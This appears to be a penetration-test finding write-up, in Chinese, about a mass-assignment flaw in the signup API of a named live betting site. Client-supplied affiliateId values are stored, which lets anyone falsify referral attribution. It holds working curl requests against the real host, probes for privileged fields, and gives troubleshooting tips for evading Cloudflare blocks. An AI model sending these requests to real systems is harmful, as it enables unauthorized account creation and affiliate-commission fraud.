# /user/signup 客户端可写 affiliateId → 归因污染（mass assignment / object binding）

实例：https://api.betterwin.com（Cloudflare 前置）
来源：task#239 / finding_id=3307（confirmed，medium）

## 1. 前置
- 零账号（注册本身就是匿名入口）；一个可收信或不可收信的格式合法邮箱即可。
- 头：`Content-Type: application/json` + `Origin: https://www.betterwin.com` + `Referer: https://www.betterwin.com/` + 桌面 UA；`curl -sk --noproxy '*'`。
- 每轮用新邮箱，避免 "email has already been taken" 干扰；串行 ≥2s。

## 2. 三档对照（同一接口，唯一变量是 affiliateId）

```bash
H=https://api.betterwin.com
C=(-H 'Content-Type: application/json' -H 'Origin: https://www.betterwin.com' -H 'Referer: https://www.betterwin.com/')

# A 档：完全不带 affiliateId（基线，验证服务端默认值）
curl -sk --noproxy '*' "${C[@]}" -X POST "$H/api/v1/user/signup" -d '{
 "email":"a<rand>@example.com","password":"Probe!Passw0rd#<rand>","phone":"13800000001",
 "firstName":"Probe","lastName":"A","currency":"USD","dateOfBirth":"1990-01-01"}'

# B 档：注入任意 affiliateId
curl -sk --noproxy '*' "${C[@]}" -X POST "$H/api/v1/user/signup" -d '{
 "email":"b<rand>@example.com","password":"Probe!Passw0rd#<rand>","phone":"13800000002",
 "firstName":"Probe","lastName":"B","currency":"USD","dateOfBirth":"1990-01-01",
 "affiliateId":9999}'

# C 档：越权字段探测（应当被白名单剔除）
curl -sk --noproxy '*' "${C[@]}" -X POST "$H/api/v1/user/signup" -d '{
 "email":"c<rand>@example.com","password":"Probe!Passw0rd#<rand>","phone":"13800000003",
 "firstName":"Probe","lastName":"C","currency":"USD","dateOfBirth":"1990-01-01",
 "affiliateId":9998,"testUser":true,"testDeposit":true,"vipLevel":9,"kycStatus":"approved"}'
```

## 3. 判据
1. **A 档**注册成功，账户落库 `affiliateId = 1`（平台默认/直营归因）。
2. **B 档**注册成功且落库 `affiliateId = 9999`（客户端值被采信）⇒ 归因可被任意注册者自写，把新用户挂到任意推广 ID 下，用于刷推广佣金/串归因。
3. **C 档**：`affiliateId=9998` 生效（可写），而 `testUser / testDeposit / vipLevel / kycStatus` **全部被剔除**（响应与 A 档同档，HAR/回读中不生效）⇒ 说明不是"整个 body 直塞 ORM"，而是**部分字段有白名单、affiliateId 被漏掉**——这正是 mass assignment 的典型形态，也是本条与"任意字段可写"的边界。
4. 回读：用注册返回的会话（或登录后）读自身档案，比对 `affiliateId`；无回读接口时以"注册响应不同 / 后台归因链变化"为准。

## 4. 失败排查
| 现象 | 原因 |
|---|---|
| 403 CF 挑战页 | 缺 Origin/Referer，或出口被风控，重试 2–4 次 |
| 422 email has already been taken | 邮箱复用，换新邮箱 |
| 500 Validation isNumeric on phone failed | phone 传了空串（见同族 kb#28802），本次必须给数字 |
| affiliateId 落库仍为 1 | 目标已加白名单（本条不成立），或字段名不同（试 affiliate_id / referralId / inviteCode） |

## 5. 影响与边界（如实）
- 成立：注册接口接受客户端 `affiliateId` 并持久化（9999 实测生效，默认 1），推广归因可被匿名注册者篡改。
- **不成立**：特权字段 `testUser / testDeposit / vipLevel / KYC` 被白名单挡掉，**未取得**测试用户/内部充值/VIP 提权/KYC 免审；不要把"affiliateId 可写"夸大成"任意字段可写"。
- 定级 medium：业务逻辑污染（佣金/归因），不直接产生资金或权限。